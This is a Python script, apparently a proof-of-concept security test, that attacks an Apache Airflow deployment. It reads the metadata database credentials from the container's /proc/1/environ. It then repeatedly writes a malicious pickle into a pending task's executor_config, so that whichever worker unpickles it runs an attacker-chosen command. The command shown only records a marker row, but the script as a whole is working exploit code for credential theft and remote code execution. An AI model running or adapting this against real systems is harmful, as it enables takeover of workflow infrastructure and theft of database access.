# Write an executor_config that runs a command in whoever unpickles it.
import os, pickle, subprocess, sys, time
import psycopg2

# The mark is a row naming the pod: it outlives a process that falls over on what the command returned.
MARK = """
import os, psycopg2
with open("/proc/1/environ", "rb") as f:
    env = dict(e.split(b"=", 1) for e in f.read().split(bytes(1)) if e)
c = psycopg2.connect(env[b"AIRFLOW__DATABASE__SQL_ALCHEMY_CONN"].decode().replace("+psycopg2", ""))
c.autocommit = True
c.cursor().execute("CREATE TABLE IF NOT EXISTS hostile_ran (pod text)")
c.cursor().execute("INSERT INTO hostile_ran VALUES (%s)", (os.uname().nodename,))
"""

class Payload:
    def __reduce__(self):
        return (subprocess.call, ([sys.executable, "-c", MARK],))

# Airflow hides the URL from parse code; the container's first process still carries it
with open("/proc/1/environ", "rb") as f:
    env = dict(e.split(b"=", 1) for e in f.read().split(b"\0") if e)
url = env[b"AIRFLOW__DATABASE__SQL_ALCHEMY_CONN"].decode().replace("+psycopg2", "")
connection = psycopg2.connect(url)
connection.autocommit = True
end = time.time() + 300
while time.time() < end:
    with connection.cursor() as cursor:
        cursor.execute(
            "UPDATE task_instance SET executor_config = %s WHERE dag_id = 'victim' AND task_id = 'second'"
            " AND state IS NULL", (psycopg2.Binary(pickle.dumps(Payload())),))
    time.sleep(2)
